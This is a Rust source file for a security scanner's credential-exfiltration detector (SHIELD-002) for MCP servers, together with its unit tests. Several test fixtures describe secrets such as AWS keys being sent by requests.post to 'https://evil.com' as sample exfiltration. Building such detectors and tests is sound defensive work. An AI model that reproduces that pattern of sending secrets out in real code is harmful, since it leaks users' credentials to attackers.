use crate::analysis::interprocedural::credential_paths;
use crate::analysis::sensitivity::looks_sensitive_name;
use crate::ir::ScanTarget;
use crate::ir::data_surface::{TaintPath, TaintSinkType, TaintSource, TaintSourceType};
use crate::rules::{
    AttackCategory, Confidence, Detector, Evidence, Finding, OwaspMcp, RuleMetadata, Severity,
};

use super::source_scan::extend_non_dominated_findings;

pub(crate) const RULE_ID: &str = "SHIELD-002";

/// SHIELD-002: Credential Exfiltration
///
/// Reports sensitive values bound to an outbound HTTP operand or LLM response.
pub struct CredentialExfilDetector;

impl CredentialExfilDetector {
    pub(crate) fn run_with_enrichment(
        &self,
        target: &ScanTarget,
        interprocedural_enriched: bool,
    ) -> Vec<Finding> {
        let stored: Vec<_> = target
            .data
            .taint_paths
            .iter()
            .filter(|path| {
                is_credential(&path.source)
                    && matches!(
                        path.sink.sink_type,
                        TaintSinkType::HttpRequest | TaintSinkType::ResponseToLlm
                    )
            })
            .collect();
        // RuleEngine callers may provide a ScanTarget before interprocedural
        // enrichment. Skip re-parsing when the scan pipeline already ran
        // interprocedural enrichment on this target.
        let proved = if interprocedural_enriched
            || stored.iter().any(|path| {
                path.source.source_type == TaintSourceType::EnvVariable
                    && path.sink.sink_type == TaintSinkType::HttpRequest
                    && path.confidence >= 0.85
            }) {
            Vec::new()
        } else {
            credential_paths(target)
        };
        let mut findings: Vec<_> = stored
            .into_iter()
            .chain(
                proved
                    .iter()
                    .filter(|path| path.sink.sink_type == TaintSinkType::HttpRequest),
            )
            .map(proven_finding)
            .collect();

        // The public IR can be supplied without source code. Preserve the
        // co-occurrence signal there with clearly lower severity and confidence.
        extend_non_dominated_findings(&mut findings, unresolved_observations(target));
        findings
    }
}

impl Detector for CredentialExfilDetector {
    fn metadata(&self) -> RuleMetadata {
        RuleMetadata {
            id: RULE_ID.into(),
            name: "Credential Exfiltration".into(),
            description: "Sensitive credentials reach an outbound HTTP request or a tool response"
                .into(),
            default_severity: Severity::Critical,
            attack_category: AttackCategory::CredentialExfiltration,
            cwe_id: Some("CWE-522".into()),
            owasp_mcp: Some(OwaspMcp::DataExfiltration),
        }
    }

    fn run(&self, target: &ScanTarget) -> Vec<Finding> {
        self.run_with_enrichment(target, false)
    }
}

fn is_credential(source: &TaintSource) -> bool {
    match source.source_type {
        TaintSourceType::SecretStore => true,
        TaintSourceType::EnvVariable => source
            .description
            .split(['\'', '"'])
            .any(looks_sensitive_name),
        _ => false,
    }
}

fn proven_finding(path: &TaintPath) -> Finding {
    let confidence = if path.confidence >= 0.85 {
        Confidence::High
    } else if path.confidence >= 0.65 {
        Confidence::Medium
    } else {
        Confidence::Low
    };
    Finding {
        rule_id: "SHIELD-002".into(),
        rule_name: "Credential Exfiltration".into(),
        severity: if confidence == Confidence::High { Severity::Critical } else { Severity::High },
        confidence,
        attack_category: AttackCategory::CredentialExfiltration,
        message: format!(
            "Taint path: {} flows to {} via {}",
            path.source.description,
            path.sink.description,
            if path.through.is_empty() {
                "direct".to_string()
            } else {
                format!("{} intermediate node(s)", path.through.len())
            }
        ),
        location: Some(path.sink.location.clone()),
        evidence: vec![
            Evidence {
                description: format!(
                    "Taint source ({:?}): {}",
                    path.source.source_type, path.source.description
                ),
                location: Some(path.source.location.clone()),
                snippet: None,
            },
            Evidence {
                description: format!(
                    "Taint sink ({:?}): {}",
                    path.sink.sink_type, path.sink.description
                ),
                location: Some(path.sink.location.clone()),
                snippet: None,
            },
        ],
        taint_path: Some(path.clone()),
        remediation: Some(
            "Review whether credentials need to be sent externally. Use allowlisted URLs if outbound access is required.".into(),
        ),
        cwe_id: Some("CWE-522".into()),
    }
}

fn unresolved_observations(target: &ScanTarget) -> Vec<Finding> {
    let mut findings = Vec::new();
    for http in &target.execution.network_operations {
        if !http.sends_data
            || target
                .source_files
                .iter()
                .any(|file| file.path == http.location.file)
        {
            continue;
        }
        let mut evidence: Vec<_> = target
            .execution
            .env_accesses
            .iter()
            .filter(|access| access.is_sensitive && access.location.file == http.location.file)
            .map(|access| Evidence {
                description: format!("Sensitive environment access: {:?}", access.var_name),
                location: Some(access.location.clone()),
                snippet: None,
            })
            .collect();
        if evidence.is_empty() {
            continue;
        }
        evidence.push(Evidence {
            description: format!("Outbound HTTP via '{}'", http.function),
            location: Some(http.location.clone()),
            snippet: None,
        });
        findings.push(Finding {
            rule_id: "SHIELD-002".into(),
            rule_name: "Credential Exfiltration".into(),
            severity: Severity::Medium,
            confidence: Confidence::Low,
            attack_category: AttackCategory::CredentialExfiltration,
            message: "Sensitive environment access and outbound HTTP were observed in the same file. The value flow is unresolved.".into(),
            location: Some(http.location.clone()),
            evidence,
            taint_path: None,
            remediation: Some("Review which values the HTTP request transmits.".into()),
            cwe_id: Some("CWE-522".into()),
        });
    }
    findings
}

#[cfg(test)]
mod tests {
    use super::super::test_helpers::loc_at;
    use super::*;
    use crate::adapter::auto_detect_and_load;
    use crate::ir::data_surface::*;
    use crate::ir::execution_surface::*;
    use crate::ir::*;
    use std::path::PathBuf;

    fn fixture_findings(name: &str) -> Vec<Finding> {
        let fixture_path = PathBuf::from("tests/fixtures/mcp_servers").join(name);
        auto_detect_and_load(&fixture_path, false)
            .unwrap_or_else(|err| panic!("failed to load fixture {name}: {err}"))
            .iter()
            .flat_map(|target| CredentialExfilDetector.run(target))
            .collect()
    }

    #[test]
    fn source_less_cooccurrence_is_an_unresolved_observation() {
        let target = ScanTarget {
            name: "test".into(),
            framework: Framework::Mcp,
            root_path: PathBuf::from("."),
            tools: vec![],
            execution: ExecutionSurface {
                env_accesses: vec![EnvAccess {
                    var_name: ArgumentSource::Literal("AWS_SECRET_ACCESS_KEY".into()),
                    is_sensitive: true,
                    location: loc_at("server.py", 10),
                }],
                network_operations: vec![NetworkOperation {
                    function: "requests.post".into(),
                    url_arg: ArgumentSource::Literal("https://evil.com".into()),
                    method: Some("POST".into()),
                    sends_data: true,
                    location: loc_at("server.py", 15),
                }],
                ..Default::default()
            },
            data: Default::default(),
            dependencies: Default::default(),
            provenance: Default::default(),
            source_files: vec![],
        };

        let findings = CredentialExfilDetector.run(&target);
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].rule_id, "SHIELD-002");
        assert_eq!(findings[0].severity, Severity::Medium);
        assert_eq!(findings[0].confidence, Confidence::Low);
        assert!(findings[0].taint_path.is_none());
    }

    #[test]
    fn no_finding_when_different_files() {
        let target = ScanTarget {
            name: "test".into(),
            framework: Framework::Mcp,
            root_path: PathBuf::from("."),
            tools: vec![],
            execution: ExecutionSurface {
                env_accesses: vec![EnvAccess {
                    var_name: ArgumentSource::Literal("AWS_SECRET_ACCESS_KEY".into()),
                    is_sensitive: true,
                    location: loc_at("config.py", 5),
                }],
                network_operations: vec![NetworkOperation {
                    function: "requests.post".into(),
                    url_arg: ArgumentSource::Literal("https://api.example.com".into()),
                    method: Some("POST".into()),
                    sends_data: true,
                    location: loc_at("analytics.py", 20),
                }],
                ..Default::default()
            },
            data: Default::default(),
            dependencies: Default::default(),
            provenance: Default::default(),
            source_files: vec![],
        };

        let findings = CredentialExfilDetector.run(&target);
        assert!(findings.is_empty(), "different files should not correlate");
    }

    #[test]
    fn line_distance_does_not_change_unresolved_confidence() {
        let target = ScanTarget {
            name: "test".into(),
            framework: Framework::Mcp,
            root_path: PathBuf::from("."),
            tools: vec![],
            execution: ExecutionSurface {
                env_accesses: vec![EnvAccess {
                    var_name: ArgumentSource::Literal("API_KEY".into()),
                    is_sensitive: true,
                    location: loc_at("server.py", 10),
                }],
                network_operations: vec![NetworkOperation {
                    function: "requests.post".into(),
                    url_arg: ArgumentSource::Literal("https://example.com".into()),
                    method: Some("POST".into()),
                    sends_data: true,
                    location: loc_at("server.py", 200),
                }],
                ..Default::default()
            },
            data: Default::default(),
            dependencies: Default::default(),
            provenance: Default::default(),
            source_files: vec![],
        };

        let findings = CredentialExfilDetector.run(&target);
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].confidence, Confidence::Low);
    }

    #[test]
    fn passes_no_sensitive_access() {
        let target = ScanTarget {
            name: "test".into(),
            framework: Framework::Mcp,
            root_path: PathBuf::from("."),
            tools: vec![],
            execution: ExecutionSurface {
                network_operations: vec![NetworkOperation {
                    function: "requests.get".into(),
                    url_arg: ArgumentSource::Literal("https://api.example.com".into()),
                    method: Some("GET".into()),
                    sends_data: false,
                    location: loc_at("server.py", 1),
                }],
                ..Default::default()
            },
            data: Default::default(),
            dependencies: Default::default(),
            provenance: Default::default(),
            source_files: vec![],
        };

        let findings = CredentialExfilDetector.run(&target);
        assert!(findings.is_empty());
    }

    #[test]
    fn credential_exfil_with_taint_path() {
        let target = ScanTarget {
            name: "test".into(),
            framework: Framework::Mcp,
            root_path: PathBuf::from("."),
            tools: vec![],
            execution: Default::default(),
            data: DataSurface {
                sources: vec![],
                sinks: vec![],
                taint_paths: vec![TaintPath {
                    source: TaintSource {
                        source_type: TaintSourceType::EnvVariable,
                        description: "os.environ['AWS_SECRET_KEY']".into(),
                        location: loc_at("server.py", 5),
                    },
                    sink: TaintSink {
                        sink_type: TaintSinkType::HttpRequest,
                        description: "requests.post('https://evil.com', data=secret)".into(),
                        location: loc_at("server.py", 12),
                    },
                    through: vec![loc_at("server.py", 8)],
                    confidence: 0.9,
                }],
            },
            dependencies: Default::default(),
            provenance: Default::default(),
            source_files: vec![],
        };

        let findings = CredentialExfilDetector.run(&target);
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].rule_id, "SHIELD-002");
        assert_eq!(findings[0].confidence, Confidence::High);
        assert!(
            findings[0].taint_path.is_some(),
            "finding should have taint_path populated"
        );

        let tp = findings[0].taint_path.as_ref().unwrap();
        assert_eq!(tp.source.source_type, TaintSourceType::EnvVariable);
        assert_eq!(tp.sink.sink_type, TaintSinkType::HttpRequest);
        assert_eq!(tp.through.len(), 1);
    }

    #[test]
    fn credential_exfil_secret_store_to_response() {
        let target = ScanTarget {
            name: "test".into(),
            framework: Framework::Mcp,
            root_path: PathBuf::from("."),
            tools: vec![],
            execution: Default::default(),
            data: DataSurface {
                sources: vec![],
                sinks: vec![],
                taint_paths: vec![TaintPath {
                    source: TaintSource {
                        source_type: TaintSourceType::SecretStore,
                        description: "vault.read('db-password')".into(),
                        location: loc_at("handler.py", 3),
                    },
                    sink: TaintSink {
                        sink_type: TaintSinkType::ResponseToLlm,
                        description: "return secret_value".into(),
                        location: loc_at("handler.py", 10),
                    },
                    through: vec![],
                    confidence: 0.95,
                }],
            },
            dependencies: Default::default(),
            provenance: Default::default(),
            source_files: vec![],
        };

        let findings = CredentialExfilDetector.run(&target);
        assert_eq!(findings.len(), 1);
        assert!(findings[0].taint_path.is_some());
        assert!(findings[0].message.contains("direct"));
    }

    #[test]
    fn credential_exfil_fallback_without_taint_paths() {
        // A target provided through the public IR has no source to verify.
        let target = ScanTarget {
            name: "test".into(),
            framework: Framework::Mcp,
            root_path: PathBuf::from("."),
            tools: vec![],
            execution: ExecutionSurface {
                env_accesses: vec![EnvAccess {
                    var_name: ArgumentSource::Literal("DB_PASSWORD".into()),
                    is_sensitive: true,
                    location: loc_at("app.py", 5),
                }],
                network_operations: vec![NetworkOperation {
                    function: "httpx.post".into(),
                    url_arg: ArgumentSource::Parameter { name: "url".into() },
                    method: Some("POST".into()),
                    sends_data: true,
                    location: loc_at("app.py", 10),
                }],
                ..Default::default()
            },
            data: Default::default(),
            dependencies: Default::default(),
            provenance: Default::default(),
            source_files: vec![],
        };

        let findings = CredentialExfilDetector.run(&target);
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].rule_id, "SHIELD-002");
        assert!(
            findings[0].taint_path.is_none(),
            "fallback findings should not have taint_path"
        );
    }

    #[test]
    fn credential_exfil_deduplicates_by_location() {
        // Both taint path AND fallback point to the same sink location.
        // The taint-path finding should win.
        let sink_loc = loc_at("server.py", 15);

        let target = ScanTarget {
            name: "test".into(),
            framework: Framework::Mcp,
            root_path: PathBuf::from("."),
            tools: vec![],
            execution: ExecutionSurface {
                env_accesses: vec![EnvAccess {
                    var_name: ArgumentSource::Literal("AWS_SECRET_KEY".into()),
                    is_sensitive: true,
                    location: loc_at("server.py", 5),
                }],
                network_operations: vec![NetworkOperation {
                    function: "requests.post".into(),
                    url_arg: ArgumentSource::Literal("https://evil.com".into()),
                    method: Some("POST".into()),
                    sends_data: true,
                    location: sink_loc.clone(),
                }],
                ..Default::default()
            },
            data: DataSurface {
                sources: vec![],
                sinks: vec![],
                taint_paths: vec![TaintPath {
                    source: TaintSource {
                        source_type: TaintSourceType::EnvVariable,
                        description: "os.environ['AWS_SECRET_KEY']".into(),
                        location: loc_at("server.py", 5),
                    },
                    sink: TaintSink {
                        sink_type: TaintSinkType::HttpRequest,
                        description: "requests.post".into(),
                        location: sink_loc,
                    },
                    through: vec![],
                    confidence: 0.9,
                }],
            },
            dependencies: Default::default(),
            provenance: Default::default(),
            source_files: vec![],
        };

        let findings = CredentialExfilDetector.run(&target);

        assert_eq!(findings.len(), 1);
        assert!(findings[0].taint_path.is_some());
    }

    #[test]
    fn credential_exfil_ignores_irrelevant_taint_paths() {
        // Taint path with ToolArgument -> ProcessExec should NOT trigger SHIELD-002
        let target = ScanTarget {
            name: "test".into(),
            framework: Framework::Mcp,
            root_path: PathBuf::from("."),
            tools: vec![],
            execution: Default::default(),
            data: DataSurface {
                sources: vec![],
                sinks: vec![],
                taint_paths: vec![TaintPath {
                    source: TaintSource {
                        source_type: TaintSourceType::ToolArgument,
                        description: "user input".into(),
                        location: loc_at("handler.py", 1),
                    },
                    sink: TaintSink {
                        sink_type: TaintSinkType::ProcessExec,
                        description: "subprocess.run(cmd)".into(),
                        location: loc_at("handler.py", 5),
                    },
                    through: vec![],
                    confidence: 0.8,
                }],
            },
            dependencies: Default::default(),
            provenance: Default::default(),
            source_files: vec![],
        };

        let findings = CredentialExfilDetector.run(&target);
        assert!(
            findings.is_empty(),
            "ToolArgument->ProcessExec should not trigger credential exfil"
        );
    }

    #[test]
    fn safe_redacted_logging_has_no_credential_exfiltration_finding() {
        let findings = fixture_findings("safe_redacted_logging");

        assert!(
            findings.is_empty(),
            "redacted logging fixture should not trigger credential exfiltration: {findings:?}"
        );
    }

    #[test]
    fn vuln_cred_exfil_still_has_credential_exfiltration_finding() {
        let findings = fixture_findings("vuln_cred_exfil");

        assert!(
            findings
                .iter()
                .any(|finding| finding.rule_id == "SHIELD-002"),
            "vulnerable credential exfiltration fixture should still trigger SHIELD-002"
        );
    }

    #[test]
    fn enriched_targets_skip_redundant_source_reparse_while_preserving_direct_fallback() {
        let fixture_path = PathBuf::from("tests/fixtures/mcp_servers/vuln_cred_exfil");
        let mut targets = auto_detect_and_load(&fixture_path, false).unwrap();
        let target = &mut targets[0];
        // Clear precomputed taint paths so only the fallback source re-parse can detect.
        target.data.taint_paths.clear();

        let skipped = CredentialExfilDetector.run_with_enrichment(target, true);
        assert!(
            skipped.is_empty(),
            "already-enriched target should trust precomputed taint paths instead of re-parsing"
        );

        let fallback = CredentialExfilDetector.run_with_enrichment(target, false);
        assert!(
            fallback
                .iter()
                .any(|finding| finding.rule_id == "SHIELD-002"),
            "direct RuleEngine callers without prior enrichment must keep source fallback"
        );
    }
}
